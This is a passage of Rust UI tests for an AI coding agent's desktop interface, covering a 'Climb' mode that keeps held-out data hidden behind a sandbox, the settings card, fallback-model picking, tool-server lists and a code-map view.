            .as_str()
            .unwrap()
            .contains("read-only: score.py, tests/"),
        "{}",
        result["meta"]
    );
    // nothing hidden: the tries keep their commands, and nothing says otherwise
    assert_eq!(result["off"], 0);
}

#[test]
fn a_climb_names_files_its_tries_may_not_open_and_starts_only_where_they_can_be_kept_hidden() {
    let Some(result) = page(
        r##"
        // the engine looks for each name in the folder, and says when this
        // computer has no sandbox to keep a hidden file hidden in
        let sandbox = false;
        replies.climb_guard = (asked) => {
          const missing = asked.hide.find((path) => path !== "data/heldout/");
          if (missing) throw `Hidden file ${missing} is not in this folder.`;
          if (!sandbox) throw "Hidden files need a sandbox, and this computer has none: run `ibexx sandbox setup` once.";
        };
        const box = document.getElementById("message");
        const hide = document.getElementById("climb-hide");
        const extra = document.getElementById("climb-extra");
        const refusal = () => ({
          said: document.getElementById("climb-problem").textContent,
          kept: box.value === "Raise the number",
          started: made("start_climb").length,
          // the field the problem is about is brought out from behind the arrow, and is where typing goes
          shown: !extra.hidden,
          at: document.activeElement.id,
        });
        pickMode("Climb");
        box.value = "Raise the number";
        document.getElementById("climb-score").value = "python score.py";
        hide.value = "data/heldot/";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        const refused = refusal();
        // as typed: spaces, and nothing between two commas
        hide.value = " data/heldout/ ,, ";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        // the file is there, and nothing here could keep the scoring command from it
        const unheld = refusal();
        sandbox = true;
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        return { refused, unheld, checked: made("climb_guard"), asked: made("start_climb"), meta: document.querySelector("#transcript .climb-meta")?.textContent || "", label: document.querySelector('label[for="climb-hide"]').textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["refused"],
        serde_json::json!({"said": "Hidden file data/heldot/ is not in this folder.", "kept": true, "started": 0, "shown": true, "at": "climb-hide"})
    );
    // no sandbox: said on the same line, and no climb starts with the file within reach
    assert_eq!(
        result["unheld"],
        serde_json::json!({"said": "Hidden files need a sandbox, and this computer has none: run `ibexx sandbox setup` once.", "kept": true, "started": 0, "shown": true, "at": "climb-hide"})
    );
    assert_eq!(
        result["checked"][1],
        serde_json::json!({"workspace": "C:/work", "hide": ["data/heldout/"], "protect": []})
    );
    assert_eq!(result["asked"].as_array().unwrap().len(), 1, "{result}");
    assert_eq!(
        result["asked"][0]["hide"],
        serde_json::json!(["data/heldout/"])
    );
    let meta = result["meta"].as_str().unwrap();
    assert!(meta.contains("hidden: data/heldout/"), "{meta}");
    assert_eq!(result["label"], "Hidden");
}

#[test]
fn the_mode_is_one_button_under_the_message_box_and_what_a_mode_needs_is_on_one_line() {
    let Some(result) = page(
        r##"
        const text = (id) => document.getElementById(id).textContent;
        // by what is drawn, not by the attribute alone: a style that sets how a line is laid out
        // can undo `hidden`, and the climb's extra fields then showed under every mode
        const hidden = () => ["until-line", "climb-line", "climb-extra"].map((id) => getComputedStyle(document.getElementById(id)).display === "none");
        const first = { mode: text("mode-name"), go: text("go-text"), lines: hidden(), marked: document.getElementById("mode-button").classList.contains("on") };
        // the list: four modes, the one in use marked, and Esc puts it away and does nothing else
        document.getElementById("mode-button").click();
        const rows = [...document.querySelectorAll("#mode-menu .menu-item")];
        const list = { words: rows.map((row) => row.querySelector(".words").textContent), current: rows.filter((row) => row.classList.contains("current")).length, drawn: rows.every((row) => row.querySelector("svg use")) };
        press(document, "Escape");
        const put = { menu: document.getElementById("mode-menu").hidden, mode: text("mode-name") };
        // a climb: its line, the button's word, and the command that scores it asked for first
        pickMode("Climb");
        const climb = { mode: text("mode-name"), go: text("go-text"), lines: hidden(), marked: document.getElementById("mode-button").classList.contains("on"), at: document.activeElement.id };
        document.getElementById("climb-score").value = "python score.py";
        document.getElementById("climb-more").click();
        const more = { lines: hidden(), open: document.getElementById("climb-more").getAttribute("aria-expanded") };
        // one mode at a time, and what was typed on a line is there when its mode is picked again
        pickMode("Until done");
        const until = { mode: text("mode-name"), go: text("go-text"), lines: hidden(), checks: document.getElementById("until-checks").value };
        pickMode("Climb");
        const back = { lines: hidden(), score: document.getElementById("climb-score").value, at: document.activeElement.id };
        // Esc on the line leaves the mode
        press(document.getElementById("climb-score"), "Escape");
        const left = { mode: text("mode-name"), lines: hidden(), at: document.activeElement.id };
        // every field of a line has a name of its own
        const unnamed = [...document.querySelectorAll(".mode-line input")].filter((field) => !field.getAttribute("aria-label") && !document.querySelector(`label[for="${field.id}"]`)).map((field) => field.id);
        // while the agent works the button stops it, whatever the mode
        pickMode("Climb");
        setBusy(true);
        const working = text("go-text");
        setBusy(false);
        return { first, list, put, climb, more, until, back, left, unnamed, working, idle: text("go-text") };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["first"],
        serde_json::json!({"mode": "Chat", "go": "Send", "lines": [true, true, true], "marked": false})
    );
    assert_eq!(
        result["list"],
        serde_json::json!({"words": ["Chat", "Plan", "Until done", "Climb"], "current": 1, "drawn": true})
    );
    assert_eq!(
        result["put"],
        serde_json::json!({"menu": true, "mode": "Chat"})
    );
    assert_eq!(
        result["climb"],
        serde_json::json!({"mode": "Climb", "go": "Start climb", "lines": [true, false, true], "marked": true, "at": "climb-score"})
    );
    assert_eq!(
        result["more"],
        serde_json::json!({"lines": [true, false, false], "open": "true"})
    );
    assert_eq!(
        result["until"],
        serde_json::json!({"mode": "Until done", "go": "Send", "lines": [false, true, true], "checks": "auto"})
    );
    assert_eq!(
        result["back"],
        serde_json::json!({"lines": [true, false, false], "score": "python score.py", "at": "message"})
    );
    assert_eq!(
        result["left"],
        serde_json::json!({"mode": "Chat", "lines": [true, true, true], "at": "message"})
    );
    assert_eq!(result["unnamed"], serde_json::json!([]));
    assert_eq!(result["working"], "Stop");
    assert_eq!(result["idle"], "Start climb");
}

#[test]
fn esc_closes_an_open_i_and_leaves_the_card_under_it_as_it_was() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        const shown = (root) => [...root.querySelectorAll(".tip")].filter((tip) => tip.getClientRects().length).length;
        // settings: the first Esc is for the (i), the second for the card
        const prefs = document.getElementById("prefs");
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const servers = prefs.querySelectorAll(".prefs-label .info")[1];
        servers.click();
        await tick();
        const card2 = {{ open: shown(prefs) }};
        press(document, "Escape");
        await tick();
        card2.afterOne = {{ hidden: prefs.hidden, tips: shown(prefs), expanded: servers.getAttribute("aria-expanded") }};
        press(document, "Escape");
        await tick();
        card2.afterTwo = prefs.hidden;

        // closed with an (i) open, however that came about: not open when the card is shown again
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        servers.setAttribute("aria-expanded", "true");
        closePrefs();
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        card2.again = {{ hidden: prefs.hidden, tips: shown(prefs) }};
        return {{ card2 }};
        "##
    )) else {
        return;
    };
    assert_eq!(result["card2"]["open"], 1);
    assert_eq!(
        result["card2"]["afterOne"],
        serde_json::json!({"hidden": false, "tips": 0, "expanded": "false"})
    );
    assert_eq!(result["card2"]["afterTwo"], true);
    assert_eq!(
        result["card2"]["again"],
        serde_json::json!({"hidden": false, "tips": 0})
    );
}

#[test]
fn a_tip_the_card_would_cut_off_under_its_i_opens_over_it() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const card = document.querySelector("#prefs .prefs-card");
        // what scrolls in a short window: the settings, under the title and over Done
        const body = card.querySelector(".setup-body");
        // a short window: the settings scroll, and the last (i) sits at the edge of what shows.
        // the title and Done take their share of it: at 300 a tip under the first (i) had no
        // room on Linux, whose letters are taller
        card.style.maxHeight = "400px";
        const button = document.querySelectorAll("#prefs .prefs-label .info")[1];
        const tip = button.nextElementSibling;
        body.scrollTop = 0;
        body.scrollTop += button.getBoundingClientRect().bottom - body.getBoundingClientRect().bottom + 6;
        button.click();
        await tick();
        const box = (node) => node.getBoundingClientRect();
        const low = {{ up: tip.classList.contains("up"), inside: box(tip).bottom <= box(body).bottom && box(tip).top >= box(body).top, over: box(tip).bottom <= box(button).top }};
        // with room under it, it opens under it as before
        button.click();
        body.scrollTop = body.scrollHeight;
        const top = document.querySelector("#prefs-switches .info");
        body.scrollTop = 0;
        top.click();
        await tick();
        const first = top.nextElementSibling;
        const high = {{ up: first.classList.contains("up"), inside: box(first).bottom <= box(body).bottom, under: box(first).top >= box(top).bottom }};
        // and the same (i), with room again, goes back under
        top.click();
        card.style.maxHeight = "2000px";
        button.click();
        await tick();
        const roomy = {{ up: tip.classList.contains("up"), scrolls: body.scrollHeight > body.clientHeight }};
        return {{ low, high, roomy, scrolled: body.scrollTop }};
        "##
    )) else {
        return;
    };
    assert_eq!(
        result["low"],
        serde_json::json!({"up": true, "inside": true, "over": true}),
        "{result}"
    );
    assert_eq!(
        result["high"],
        serde_json::json!({"up": false, "inside": true, "under": true}),
        "{result}"
    );
    assert_eq!(result["roomy"]["up"], false, "{result}");
}

#[test]
fn in_a_short_window_the_settings_scroll_and_done_stays_in_sight() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const card = document.querySelector("#prefs .prefs-card");
        const body = card.querySelector(".setup-body");
        const done = document.getElementById("prefs-done");
        // a window 600 pixels high leaves the card 524
        card.style.maxHeight = "524px";
        await tick();
        const box = (node) => node.getBoundingClientRect();
        const seen = () => box(done).bottom <= box(card).bottom && box(done).top >= box(card).top;
        const before = seen();
        body.scrollTop = body.scrollHeight;
        await tick();
        return {{ scrolls: body.scrollHeight > body.clientHeight, before, after: seen(), title: box(card.querySelector("h1")).top >= box(card).top }};
        "##
    )) else {
        return;
    };
    // the settings scroll between the title and Done, and both stay where they are
    assert_eq!(
        result,
        serde_json::json!({"scrolls": true, "before": true, "after": true, "title": true})
    );
}

/// What the settings screen is handed in these tests.
const PREFS: &str = r##"
        replies.prefs = {
          topo: true, diagnostics: true, shorten: true, delegate: false, scripting: false, lookup: false,
          shorten_at: 100000, topo_files: 20000,
          fallback: ["claude-sonnet-5-5"],
          servers: [
            { name: "relay", target: "http://127.0.0.1:8787/mcp", headers: [["Authorization", "Bearer ${RELAY_TOKEN}"]] },
            { name: "files", target: "npx files .", headers: [] },
          ],
          file: "C:/home/.ibexx/settings.json",
        };
        replies.set_pref = (asked) => ({ ...replies.prefs, [asked.name]: asked.on });
        replies.set_fallback = (asked) => (replies.prefs = { ...replies.prefs, fallback: asked.models });
        replies.set_shorten_at = (asked) => (replies.prefs = { ...replies.prefs, shorten_at: asked.tokens });
        replies.set_topo_files = (asked) => (replies.prefs = { ...replies.prefs, topo_files: asked.files });
        replies.set_servers = () => replies.prefs;
"##;

#[test]
fn the_code_maps_info_says_helpers_still_use_it_only_while_that_is_so() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        // the settings file says nothing: the main agent is without it, the helpers have it
        replies.prefs = {{ ...replies.prefs, topo: false, topo_helpers: true }};
        // switched on, both have it; switched off by the person, neither
        replies.set_pref = (asked) => ({{ ...replies.prefs, topo: asked.on, topo_helpers: asked.on }});
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const row = document.querySelector("#prefs-switches .pref");
        // the marker of the switch has a third place, for the state its two ends cannot show
        const said = () => [row.querySelector(".what").textContent, row.querySelector(".state").textContent, row.querySelector(".switch").getAttribute("aria-checked"), row.querySelector(".switch").dataset.at];
        const unset = said();
        row.click();
        for (let n = 0; n < 4; n++) await tick();
        const on = said();
        row.click();
        for (let n = 0; n < 4; n++) await tick();
        const off = said();
        const others = [...document.querySelectorAll("#prefs-switches .pref .state")].slice(1).map((line) => line.textContent);
        const places = [...document.querySelectorAll("#prefs-switches .pref .switch")].slice(1).map((flip) => flip.dataset.at);
        return {{ unset, on, off, others, places }};
        "##
    )) else {
        {
            return;
        }
    };
    // it read as plainly off while the helpers used the map
    assert_eq!(
        result["unset"],
        serde_json::json!([
            "Code map",
            "Off here. Helpers still use it.",
            "false",
            "part"
        ])
    );
    assert_eq!(
        result["on"],
        serde_json::json!(["Code map", "", "true", "on"])
    );
    assert_eq!(
        result["off"],
        serde_json::json!(["Code map", "", "false", "off"])
    );
    // no other switch has such a state to tell
    assert_eq!(
        result["others"],
        serde_json::json!(["", "", "", "", "", ""])
    );
    assert_eq!(
        result["places"],
        serde_json::json!(["on", "on", "off", "off", "off", "off"])
    );
}

#[test]
fn a_setting_keeps_its_sentence_behind_an_i_and_shows_it_when_asked() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const rows = [...document.querySelectorAll("#prefs-switches .pref")];
        const shown = (tip) => getComputedStyle(tip).display !== "none";
        const tips = () => [...document.querySelectorAll("#prefs .tip")].filter(shown).length;
        const before = tips();
        const first = rows[0].querySelector(".info");
        first.click();
        await tick();
        const open = {{ tips: tips(), expanded: first.getAttribute("aria-expanded"), named: first.getAttribute("aria-label"), mark: first.textContent,
          told: document.getElementById(first.getAttribute("aria-describedby")) === rows[0].querySelector(".tip") }};
        // another (i) takes its place, and a click elsewhere closes it
        rows[1].querySelector(".info").click();
        await tick();
        const moved = [first.getAttribute("aria-expanded"), rows[1].querySelector(".info").getAttribute("aria-expanded"), tips()];
        document.getElementById("prefs-title").click();
        await tick();
        const closed = tips();
        // the labels of the two lists carry one too
        const lists = [...document.querySelectorAll("#prefs .prefs-label .info")].map((button) => button.getAttribute("aria-label"));
        return {{
          before, open, moved, closed, lists,
          flips: made("set_pref").length,
          lines: document.querySelectorAll("#prefs-switches .how").length,
          says: rows.map((row) => row.querySelector(".says").textContent),
          measured: rows.map((row) => row.querySelector(".measured")?.textContent || ""),
        }};
        "##
    )) else {
        return;
    };
    // nothing is explained until it is asked for, and asking flips no switch
    assert_eq!(result["before"], 0);
    assert_eq!(result["lines"], 0);
    assert_eq!(result["flips"], 0);
    assert_eq!(
        result["open"],
        serde_json::json!({"tips": 1, "expanded": "true", "named": "About Code map", "mark": "i", "told": true})
    );
    assert_eq!(result["moved"], serde_json::json!(["false", "true", 1]));
    assert_eq!(result["closed"], 0);
    assert_eq!(
        result["lists"],
        serde_json::json!(["About Fallback models", "About Tool servers"])
    );
    // one short sentence each: the screen is not where a thing is explained at length. the
    // code map's says what the map is as well as what it is for, so it has two
    for (at, says) in result["says"].as_array().unwrap().iter().enumerate() {
        let says = says.as_str().unwrap();
        let (longest, sentences) = if at == 0 { (220, 2) } else { (80, 1) };
        assert!(says.len() <= longest, "too long for an (i): {says}");
        assert!(
            says.matches(". ").count() < sentences,
            "too many sentences: {says}"
        );
        assert!(says.ends_with('.'), "{says}");
    }
    assert!(result["says"][0]
        .as_str()
        .unwrap()
        .starts_with("A graph of your code"));
    // a number is said only where a test gave one: shortening has had none
    let measured = result["measured"].as_array().unwrap();
    assert!(measured[0].as_str().unwrap().contains('%'));
    assert_eq!(measured[2], "");
}

#[test]
fn the_settings_card_opens_from_the_keyboard_and_keeps_a_switch_the_moment_it_is_flipped() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        // both, so the same press is the settings key on a Mac and elsewhere
        press(document, ",", {{ ctrlKey: true, metaKey: true }});
        for (let n = 0; n < 4; n++) await tick();
        const rows = [...document.querySelectorAll("#prefs-switches .setup-row")];
        const shown = rows.map((row) => [row.querySelector(".what").textContent, row.querySelector(".switch").getAttribute("aria-checked")]);
        rows[3].click();
        for (let n = 0; n < 4; n++) await tick();
        const flipped = rows[3].querySelector(".switch").getAttribute("aria-checked");
        const typed = document.getElementById("prefs-fallback-name").textContent;
        press(document, "Escape");
        await tick();
        return {{ shown, asked: made("set_pref"), flipped, typed, said: document.getElementById("prefs-said").textContent, closed: document.getElementById("prefs").hidden }};
        "##
    )) else {
        return;
    };
    assert_eq!(
        result["shown"],
        serde_json::json!([
            ["Code map", "true"],
            ["Check edits", "true"],
            ["Shorten long conversations", "true"],
            ["Editing helpers", "false"],
            ["Script tool", "false"],
            // in the settings file it had a key, and on the screen no switch
            ["Name lookup", "false"],
            // this window's own: it was a mark under the message box
            ["Browser", "false"]
        ])
    );
    assert_eq!(
        result["asked"],
        serde_json::json!([{"name": "delegate", "on": true}])
    );
    assert_eq!(result["flipped"], "true");
    assert_eq!(result["typed"], "Sonnet 5.5");
    assert_eq!(result["said"], "Counts from your next message.");
    assert_eq!(result["closed"], true);
}

#[test]
fn done_keeps_the_lists_as_typed_and_a_list_that_is_refused_keeps_the_card_open() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        // a third server, added and filled in
        document.getElementById("prefs-add").click();
        const fresh = [...document.querySelectorAll("#prefs-servers .prefs-server")].pop().querySelectorAll("input");
        fresh[0].value = "docs";
        fresh[1].value = "https://docs.example/mcp";
        fresh[2].value = "X-Api-Key: ${{DOCS_KEY}}";
        // and the second taken away
        document.querySelectorAll("#prefs-servers .prefs-server")[1].querySelector(".remove").click();
        document.getElementById("prefs-done").click();
        for (let n = 0; n < 6; n++) await tick();
        const kept = {{ fallback: made("set_fallback"), servers: made("set_servers"), closed: document.getElementById("prefs").hidden }};
        // a list the engine refuses: said, and the card stays
        replies.set_servers = () => {{ throw "two tool servers are called relay"; }};
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        document.getElementById("prefs-done").click();
        for (let n = 0; n < 6; n++) await tick();
        return {{ ...kept, open: !document.getElementById("prefs").hidden, said: document.getElementById("prefs-said").textContent, kind: document.getElementById("prefs-said").className }};
        "##
    )) else {
        return;
    };
    // the fallback models are kept when one is picked, not with Done
    assert_eq!(result["fallback"], serde_json::json!([]));
    assert_eq!(
        result["servers"],
        serde_json::json!([{"servers": [
            {"name": "relay", "target": "http://127.0.0.1:8787/mcp", "headers": [["Authorization", "Bearer ${RELAY_TOKEN}"]]},
            {"name": "docs", "target": "https://docs.example/mcp", "headers": [["X-Api-Key", "${DOCS_KEY}"]]}
        ]}])
    );
    assert_eq!(result["closed"], true);
    assert_eq!(result["open"], true);
    assert_eq!(result["said"], "two tool servers are called relay");
    assert_eq!(result["kind"], "problem");
}

#[test]
fn the_fallback_models_are_picked_from_a_list_and_kept_the_moment_one_is_picked() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const name = () => document.getElementById("prefs-fallback-name").textContent;
        const row = (words) => [...document.querySelectorAll("#prefs-fallback-menu .menu-item")].find((row) => row.querySelector(".words").textContent === words);
        const before = name();
        document.getElementById("prefs-fallback").click();
        await tick();
        const offered = [...document.querySelectorAll("#prefs-fallback-menu .menu-item .words")].map((words) => words.textContent);
        // a second one, tried after the first
        row("Haiku 5.5").click();
        for (let n = 0; n < 4; n++) await tick();
        const two = name();
        document.getElementById("prefs-fallback").click();
        await tick();
        const order = [...document.querySelectorAll("#prefs-fallback-menu .menu-item.current")].map((row) => [row.querySelector(".words").textContent, row.querySelector(".sub")?.textContent || ""]);
        row("None").click();
        for (let n = 0; n < 4; n++) await tick();
        return {{ before, offered, two, order, none: name(), asked: made("set_fallback"), boxes: document.querySelectorAll("input#prefs-fallback").length, open: !document.getElementById("prefs").hidden }};
        "##
    )) else {
        return;
    };
    assert_eq!(result["before"], "Sonnet 5.5");
    // no line to type model ids into: the models of what is connected, and none
    assert_eq!(result["boxes"], 0);
    assert_eq!(
        result["offered"],
        serde_json::json!(["None", "Opus 5.5", "Sonnet 5.5", "Haiku 5.5", "Fable 5.2"])
    );
    assert_eq!(result["two"], "Sonnet 5.5, Haiku 5.5");
    // which is tried first is said beside each
    assert_eq!(
        result["order"],
        serde_json::json!([["Sonnet 5.5", "1"], ["Haiku 5.5", "2"]])
    );
    assert_eq!(result["none"], "None");
    assert_eq!(
        result["asked"],
        serde_json::json!([{"models": ["claude-sonnet-5-5", "claude-haiku-5-5"]}, {"models": []}])
    );
    assert_eq!(result["open"], true);
}

#[test]
fn shortening_has_a_figure_beside_its_switch_that_is_greyed_while_it_is_off() {
    let Some(result) = page(&format!(
        r##"{PREFS}
        replies.set_pref = (asked) => (replies.prefs = {{ ...replies.prefs, [asked.name]: asked.on }});
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        const row = document.querySelectorAll("#prefs-switches .pref")[2];
        const box = row.querySelector(".amount input");
        // whether it can be typed in, what it says, and its unit
        const shown = () => [!box.disabled, box.value, row.querySelector(".amount span").textContent];
        // how far the switch is from the end of its row
        const fromEnd = () => Math.round(row.getBoundingClientRect().right - row.querySelector(".switch").getBoundingClientRect().right);
        const end = fromEnd();
        const on = shown();
        // a click in the figure is not a flip of the switch
        box.click();
        for (let n = 0; n < 4; n++) await tick();
        const flips = made("set_pref").length;
        box.value = "60,000";
        box.dispatchEvent(new Event("change"));
        for (let n = 0; n < 4; n++) await tick();
        const typed = shown();
        // one the engine refuses is said, and the figure goes back to what counts
        replies.set_shorten_at = () => {{ throw "Shorten at 5,000 tokens or more."; }};
        box.value = "12";
        box.dispatchEvent(new Event("change"));
        for (let n = 0; n < 4; n++) await tick();
        const refused = [box.value, document.getElementById("prefs-said").textContent, document.getElementById("prefs-said").className];
        row.click();
        for (let n = 0; n < 4; n++) await tick();
        // off: the figure stays where it was, greyed, and the switch stays at the end of the row.
        // with the figure taken away the switch slid over to the name
        const off = shown().concat([getComputedStyle(row.querySelector(".amount")).display !== "none", row.querySelector(".amount").classList.contains("off"), fromEnd() === end]);
        // the map's size counts whichever way its switch stands: the helpers and the picture use it
        const map = document.querySelectorAll("#prefs-switches .pref")[0];
        map.click();
        for (let n = 0; n < 4; n++) await tick();
        const files = [getComputedStyle(map.querySelector(".amount")).display !== "none", map.querySelector(".amount input").value, map.querySelector(".amount span").textContent, map.querySelector(".switch").getAttribute("aria-checked")];
        map.querySelector(".amount input").value = "2000";
        map.querySelector(".amount input").dispatchEvent(new Event("change"));
        for (let n = 0; n < 4; n++) await tick();
        return {{ on, flips, typed, refused, off, files, asked: made("set_shorten_at"), sized: made("set_topo_files"), amounts: document.querySelectorAll("#prefs-switches .amount").length }};
        "##
    )) else {
        return;
    };
    assert_eq!(result["on"], serde_json::json!([true, "100,000", "tokens"]));
    assert_eq!(result["flips"], 0);
    assert_eq!(
        result["typed"],
        serde_json::json!([true, "60,000", "tokens"])
    );
    assert_eq!(
        result["asked"],
        serde_json::json!([{"tokens": 60000}, {"tokens": 12}])
    );
    assert_eq!(
        result["refused"],
        serde_json::json!(["60,000", "Shorten at 5,000 tokens or more.", "problem"])
    );
    assert_eq!(
        result["off"],
        serde_json::json!([false, "60,000", "tokens", true, true, true])
    );
    assert_eq!(
        result["files"],
        serde_json::json!([true, "20,000", "files", "false"])
    );
    assert_eq!(result["sized"], serde_json::json!([{"files": 2000}]));
    // only the two switches that go by a figure have one
    assert_eq!(result["amounts"], 2);
}

/// A small folder's map as the engine hands it over: five files in three folders, one of them
/// joined to nothing, and the engine's answers about a file worked out from the same graph.
const GROUND: &str = r##"
        replies.code_map = {
          files: 5, cut: 0, left_out: 0, limit: 20000,
          nodes: [
            { path: "src/tools.rs", rank: 0.5, used_by: 2, uses: 0, defs: 30, recent: false, lang: "Rust", names: ["ToolCtx", "Registry"] },
            { path: "src/agent.rs", rank: 0.3, used_by: 2, uses: 1, defs: 12, recent: true, lang: "Rust", names: ["Agent", "run"] },
            { path: "src/main.rs", rank: 0.12, used_by: 0, uses: 2, defs: 4, recent: false, lang: "Rust", names: ["main"] },
            { path: "tests/agent.rs", rank: 0.05, used_by: 0, uses: 1, defs: 2, recent: false, lang: "Rust", names: ["a_run_ends"] },
            { path: "docs/gen.py", rank: 0.03, used_by: 0, uses: 0, defs: 1, recent: false, lang: "Python", names: ["render"] },
          ],
          // the last one is a link inferred from a name, the others read from imports
          edges: [[1, 0, 1], [2, 0, 1], [2, 1, 1], [3, 1, 0]],
        };
        {
          const G = replies.code_map;
          const at = (path) => G.nodes.findIndex((node) => node.path === path);
          const users = (i) => G.edges.filter((edge) => edge[1] === i).map((edge) => edge[0]);
          const used = (i) => G.edges.filter((edge) => edge[0] === i).map((edge) => edge[1]);
          const walk = (start, end, step) => {
            const from = new Map([[start, -1]]);
            const queue = [start];
            while (queue.length) {
              const i = queue.shift();
              if (i === end) {
                const hops = [];
                for (let j = end; j >= 0; j = from.get(j)) hops.unshift(G.nodes[j].path);
                return hops;
              }
              for (const j of step(i)) if (!from.has(j)) (from.set(j, i), queue.push(j));
            }
            return [];
          };
          replies.code_map_file = ({ path }) => {
            const i = at(path);
            if (i < 0) throw `${path} is not in the map`;
            const seen = new Set([i]);
            const next = [i];
            while (next.length) for (const u of users(next.pop())) if (!seen.has(u)) (seen.add(u), next.push(u));
            return {
              path, lang: G.nodes[i].lang, place: i + 1, files: G.files, recent: G.nodes[i].recent,
              defines: G.nodes[i].names.map((name, k) => ({ name, kind: "function", line: 10 + k })),
              uses: used(i).map((j) => ({ path: G.nodes[j].path, names: G.nodes[j].names, kind: 1 })),
              used_by: users(i).map((j) => ({ path: G.nodes[j].path, names: G.nodes[i].names.slice(0, 1), kind: 1 })),
              uses_count: used(i).length, used_by_count: users(i).length, reach: seen.size - 1,
              changes_with: i === 1 ? [{ path: "tests/agent.rs", times: 9, mapped: true }, { path: "Cargo.lock", times: 4, mapped: false }] : [],
            };
          };
          replies.code_map_trace = ({ from, to }) => {
            const uses = walk(at(from), at(to), used);
            if (uses.length) return { hops: uses, way: "uses" };
            const back = walk(at(from), at(to), users);
            return back.length ? { hops: back, way: "used_by" } : { hops: [], way: "" };
          };
          replies.code_map_impact = ({ path }) => {
            const seen = new Set([at(path)]);
            let ring = [at(path)];
            const rings = [];
            while (ring.length && rings.length < 4) {
              const next = [];
              for (const i of ring) for (const u of users(i)) if (!seen.has(u)) (seen.add(u), next.push(u));
              if (!next.length) break;
              rings.push(next.map((j) => G.nodes[j].path));
              ring = next;
            }
            return { rings, all: seen.size - 1 };
          };
        }
        // what a test reads off the map and off the facts beside it
        window.openMap = async () => {
          document.querySelector('#parts [data-part="map"]').click();
          for (let n = 0; n < 6; n++) await tick();
        };
        window.openLarge = async () => {
          await openMap();
          document.getElementById("map-grow").click();
          for (let n = 0; n < 2; n++) await tick();
        };
        window.peak = (path, chart = "map-chart") => document.querySelector(`#${chart} .peak[data-path="${path}"]`);
        window.pickPeak = async (path, chart = "map-chart") => {
          peak(path, chart).dispatchEvent(new Event("click"));
          for (let n = 0; n < 4; n++) await tick();
        };
        window.factsOf = (box = "map-facts") => {
          const facts = document.getElementById(box);
          return {
            file: facts.querySelector(".map-file")?.textContent || "",
            said: [...facts.querySelectorAll(".map-said, .map-hint")].map((line) => line.textContent),
            heads: [...facts.querySelectorAll("h3")].map((head) => head.textContent),
            rows: [...facts.querySelectorAll(".map-row")].map((row) => [...row.children].map((part) => part.textContent)),
            acts: [...facts.querySelectorAll(".map-act")].map((act) => act.textContent),
            defs: [...facts.querySelectorAll(".map-defs .def")].map((def) => def.textContent),
          };
        };
        window.act = async (words, box = "map-large-facts") => {
          [...document.querySelectorAll(`#${box} .map-act`)].find((button) => button.textContent === words).click();
          for (let n = 0; n < 4; n++) await tick();
        };
"##;

#[test]
fn the_code_map_is_drawn_as_ground_with_a_peak_for_each_file() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openMap();
        const chart = document.getElementById("map-chart");
        const peaks = () => [...chart.querySelectorAll(".peak")];
        const drawn = {
          asked: made("code_map"),
          shown: !document.getElementById("map-shown").hidden,
          peaks: peaks().map((one) => one.dataset.path).sort(),
          lines: chart.querySelectorAll(".contour").length > 2,
          named: [...chart.querySelectorAll("text")].map((text) => text.textContent),
          count: document.getElementById("map-count").textContent,
          facts: factsOf(),
        };
        // the most used file stands highest
        const height = (path) => Number(peak(path).querySelector(".hit").getAttribute("r"));
        const taller = height("src/tools.rs") > height("tests/agent.rs");
        // the same code is the same ground: worked out twice, every file stands where it stood
        const where = () => peaks().map((one) => one.querySelector(".hit").getAttribute("cx") + "," + one.querySelector(".hit").getAttribute("cy")).join(" ");
        const first = where();
        const twice = JSON.stringify(placePeaks(ground.graph)) === JSON.stringify(placePeaks(ground.graph)) && JSON.stringify(placePeaks(ground.graph)) === JSON.stringify(ground.at);
        document.querySelector('#parts [data-part="now"]').click();
        await openMap();
        return { drawn, taller, same: where() === first && twice, asks: made("code_map").length };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    let drawn = &result["drawn"];
    assert_eq!(
        drawn["asked"],
        serde_json::json!([{"workspace": "C:/work"}])
    );
    assert_eq!(drawn["shown"], true);
    assert_eq!(
        drawn["peaks"],
        serde_json::json!([
            "docs/gen.py",
            "src/agent.rs",
            "src/main.rs",
            "src/tools.rs",
            "tests/agent.rs"
        ])
    );
    assert_eq!(drawn["lines"], true);
    assert_eq!(drawn["named"][0], "tools.rs");
    // nothing was cut and every file is drawn: nothing to say of it
    assert_eq!(drawn["count"], "");
    // with no file picked, the files the code leans on most, each a row to go to
    assert_eq!(drawn["facts"]["heads"], serde_json::json!(["Most used"]));
    assert_eq!(
        drawn["facts"]["rows"][0],
        serde_json::json!(["tools.rs", "src", "2 use it"])
    );
    assert_eq!(drawn["facts"]["rows"].as_array().unwrap().len(), 5);
    assert_eq!(result["taller"], true);
    assert_eq!(result["same"], true);
    // a folder already drawn is not asked for again
    assert_eq!(result["asks"], 1);
}

#[test]
fn a_file_picked_on_the_map_says_what_it_uses_and_what_uses_it_by_name() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openMap();
        const chart = document.getElementById("map-chart");
        await pickPeak("src/agent.rs");
        const picked = {
          facts: factsOf(),
